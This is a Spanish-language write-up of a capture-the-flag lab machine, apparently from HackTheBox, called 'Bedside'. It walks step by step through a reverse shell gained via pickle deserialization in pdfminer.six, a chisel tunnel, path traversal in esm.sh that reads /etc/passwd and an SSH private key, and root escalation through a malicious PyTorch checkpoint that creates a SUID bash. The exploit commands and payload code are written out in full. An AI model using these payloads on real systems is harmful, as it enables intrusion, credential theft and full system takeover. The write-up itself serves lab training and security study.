# Bedside

**Dificultad:** Media

***

### Enumeración

#### Puertos y servicios

El escaneo inicial se hizo directamente contra la IP y encontró dos puertos expuestos:

```bash
nmap -p- -sS --open --min-rate 1000 -n -vvv -Pn -oG nmap/allPorts 10.129.171.18
```

```
22/tcp open  ssh
80/tcp open  http
```

Al descubrir el puerto 80, añadí el dominio principal a `/etc/hosts` para poder enumerar el sitio web y su virtual hosting:

```bash
echo '10.129.171.18 bedside.htb' | sudo tee -a /etc/hosts
```

La enumeración de versiones identificó OpenSSH 10.0p2 y Apache 2.4.68 sobre Debian:

```bash
nmap -p22,80 -sVC -oN nmap/targeted 10.129.171.18
```

```
22/tcp open  ssh   OpenSSH 10.0p2 Debian 7+deb13u4
80/tcp open  http  Apache httpd 2.4.68
```

La web principal es una página informativa de Bedside Clinic. Al no encontrar una funcionalidad interesante en el sitio inicial, enumeré virtual hosts:

```bash
ffuf -u http://bedside.htb/ \
	-H 'Host: FUZZ.bedside.htb' \
	-w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt \
	-ac
```

Entre los resultados apareció `research.bedside.htb`, un portal que permite subir imágenes médicas y documentos. El portal también admite ficheros comprimidos y procesa los PDF de forma asíncrona. La cabecera `X-Powered-By: pdfminer.six` revela la biblioteca que se utiliza para procesarlos.

Añadí también el subdominio descubierto al archivo de hosts para acceder al portal:

```bash
echo '10.129.171.18 research.bedside.htb' | sudo tee -a /etc/hosts
```

### Explotación

#### Acceso inicial: `datawrangler`

##### Deserialización insegura en `pdfminer.six`

La versión de `pdfminer.six` del portal es vulnerable a **CVE-2025-64512**: al procesar un PDF especialmente preparado puede cargar un fichero `.pickle.gz` indicado por el propio documento. Como la deserialización de `pickle` puede ejecutar código, es posible obtener ejecución de comandos en el proceso que analiza los PDF.

En `exploits/gen_payload.py` preparé el generador que acompaña a estos apuntes. El parámetro `--path` debe ser la ruta de destino en el servidor **sin** la extensión `.pickle.gz`; el comando de ejemplo abre una conexión inversa a mi equipo:

```bash
python3 exploits/gen_payload.py \
	--path '/var/www/research.bedside.htb/uploads/pwned' \
	--command 'bash -c "bash -i >& /dev/tcp/10.10.14.65/4444 0>&1" &' \
	--pdf-out exploits/trigger.pdf \
	--gz-out exploits/pwned.pickle.gz
```

El generador produce dos archivos: `pwned.pickle.gz`, que contiene el objeto serializado, y `trigger.pdf`, que referencia la ruta donde quedará el pickle. Inicié el listener:

```bash
nc -lvnp 4444
```

Subí primero `pwned.pickle.gz` y después `trigger.pdf` desde `http://research.bedside.htb`. El servicio `pdf_watcher.py` revisa la carpeta de subidas cada 30 segundos y pasa los PDF por `pdf2txt.py`. Al procesar el PDF de activación, el proceso cargó el pickle y recibí la conexión:

```
datawrangler@data-wrangler:/app$ id
uid=988(datawrangler) gid=1001(dataops) groups=1001(dataops)
```

Antes de continuar, comprobé el contexto de la shell. `id` identificó la cuenta `datawrangler` y `pwd` mostró que estaba en `/app`. Para obtener una terminal más cómoda, usé una PTY de Python y ajusté el terminal local:

```bash
export TERM=xterm
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

Después ejecuté estos comandos de enumeración local:

```bash
id
pwd
ls -la /
cat /proc/net/fib_trie
ls /sys/class/net/
cat /proc/net/route
```

En la salida de `ls -la /` apareció `/.dockerenv`, un indicador habitual de Docker. `cat /proc/net/fib_trie` mostró las redes `10.129.0.0/16` y `172.17.0.0/16`, mientras que `ls /sys/class/net/` listó `docker0`, `eth0` y `lo`. En conjunto, estos resultados confirmaron que la shell estaba dentro de un contenedor con conectividad a la red Docker, no en una shell directa del host. La tabla de rutas y las pruebas posteriores contra `172.17.0.1` permitieron identificar y explorar el servicio interno del host.

#### Movimiento lateral: del contenedor a `developer`

##### Enumeración de la red interna

En el contenedor no estaban disponibles herramientas habituales como `ip`, `ss` o `nmap`. La presencia de `/.dockerenv`, la interfaz `docker0` y la tabla de rutas mostraron que estaba dentro de una red Docker. Como siguiente paso, quise comprobar si el host de Docker exponía servicios accesibles desde el contenedor. Mi idea inicial fue escribir un pequeño script para probar puertos con Bash y `/dev/tcp`.

Mientras me dirigía a `/tmp` para preparar ese script, encontré que ya había uno allí. Lo revisé y comprobé que `portscan.sh` escaneaba los puertos del 1 al 5000 usando `/dev/tcp` y `timeout`:

```bash
cd /tmp
ls -l portscan.sh
cat portscan.sh
```

El gateway del host era `172.17.0.1`. Como el archivo no tenía permisos de ejecución, se los añadí y ejecuté el escaneo contra esa dirección:

```bash
chmod u+x portscan.sh
./portscan.sh 172.17.0.1
```

El resultado mostró los puertos 22, 80 y **3000** abiertos. El servicio HTTP del 3000 sirve un visor de imágenes de desarrollo (React/esm.sh). Desde el contenedor confirmé el servicio con:

```bash
curl http://172.17.0.1:3000/
```

Para acceder al servicio desde mi máquina de ataque, levanté un servidor Chisel:

```bash
./exploits/chisel server --reverse --port 9001
```

Y desde el contenedor inicié el cliente, una vez descargado el binario:

```bash
./chisel client 10.10.14.65:9001 R:3000:172.17.0.1:3000
```

El puerto remoto quedó disponible localmente en `127.0.0.1:3000`. El túnel es opcional: también se pueden hacer las peticiones directamente desde la shell del contenedor.

##### Lectura arbitraria de archivos y clave SSH

Para investigar el servicio del puerto 3000, primero inspeccioné el HTML y el código fuente que devolvía el visor. Vi referencias al entorno de desarrollo y a `esm.sh` (por ejemplo, la ruta `@hmr` y el mensaje de consola «Built with esm.sh/x»), así que busqué información sobre ese servicio.

La búsqueda me llevó al advisory de GitHub [GHSA-49pv-gwxp-532r](https://github.com/advisories/GHSA-49pv-gwxp-532r), que documenta una vulnerabilidad de **Local File Inclusion (LFI)** en esm.sh, identificada como **CVE-2025-59341**. El advisory muestra que una ruta especialmente construida con segmentos `../` puede hacer que el servicio lea archivos locales. A partir de esa referencia probé el traversal contra el servicio interno de Bedside.

Es importante usar `--path-as-is` para que `curl` no normalice los segmentos `../`. Primero adapté la ruta del PoC del advisory para leer `/etc/passwd` a través del servicio:

```bash
# Leer /etc/passwd
curl --path-as-is 'http://localhost:3000/pr/x/y@99/../../../../../../../../../../etc/passwd?raw=1&module=1'
```

La respuesta confirmó la lectura arbitraria y reveló la cuenta `developer`. Después probé a leer su clave privada SSH `id_rsa`:

```bash
curl --path-as-is 'http://localhost:3000/pr/x/y@99/../../../../../../../../../../home/developer/.ssh/id_rsa?raw=1&module=1'
```

Guardé la clave en `content/id_rsa`, ajusté sus permisos y entré por SSH al host:

```bash
chmod 600 content/id_rsa
ssh -i content/id_rsa developer@bedside.htb
```

Ya como `developer`, la flag de usuario se encuentra en:

```bash
cat /home/developer/user.txt
```

### Escalada

#### Escalada de privilegios: root

##### Checkpoint PyTorch controlado

Como `developer`, revisé los comandos autorizados por `sudo`:

```bash
sudo -l
```

La regla permite ejecutar como root `/usr/bin/python3 /opt/trainer/bedside_trainer.py`. El entrenador MONAI carga el checkpoint más reciente de `/datastore/checkpoints/*.pt`. Esa carpeta es escribible y los checkpoints de PyTorch se deserializan; por tanto, un checkpoint controlado puede ejecutar código durante la carga.

Este comportamiento está relacionado con **CVE-2025-58756**: MONAI contiene rutas de carga insegura de checkpoints que pueden deserializar datos no confiables y permitir ejecución de código. El advisory indica que las versiones anteriores a 1.5.1 están afectadas y que se corrigió en 1.5.1. En este caso, el script del host usa `CheckpointLoader` para cargar un checkpoint `.pt` colocado en una carpeta que podemos escribir.

En la sesión observé que `/tmp` está montado con `noexec`, así que elegí `/var/tmp` para el binario SUID. Desde `developer` creé el checkpoint:

```bash
cat > /tmp/make_payload.py <<'PY'
import os
import torch

class RCE:
		def __reduce__(self):
				return (os.system, (
						"cp /bin/bash /var/tmp/rootbash && chmod 4755 /var/tmp/rootbash",
				))

torch.save(
		{"model": RCE()},
		"/datastore/checkpoints/checkpoint_epoch_999999.pt",
)
PY

python3 /tmp/make_payload.py
```

El entrenador necesita al menos una imagen válida —por ejemplo, un PNG— en `/datastore/processed/` para construir el `DataLoader` y llegar a la carga del checkpoint. Si `processed` está vacío, el script intenta promover archivos válidos desde `/datastore/staging/`; si tampoco encuentra ninguno, termina antes de cargar el checkpoint. En mi ejecución encontró una muestra:

```
Using 1 samples for training.
Found checkpoint /datastore/checkpoints/checkpoint_epoch_999999.pt, loading with CheckpointLoader...
```

Ejecuté el comando autorizado sin añadir argumentos:

```bash
sudo /usr/bin/python3 /opt/trainer/bedside_trainer.py
```

El programa terminó después con un `TypeError` al intentar usar el valor devuelto por `os.system` como `state_dict`. Ese error ocurre **después** de ejecutar el comando del pickle, por lo que no impidió crear `/var/tmp/rootbash` con el bit SUID.

```bash
ls -l /var/tmp/rootbash
# -rwsr-xr-x ... root root ... /var/tmp/rootbash

/var/tmp/rootbash -p
whoami
# root
cat /root/root.txt
```
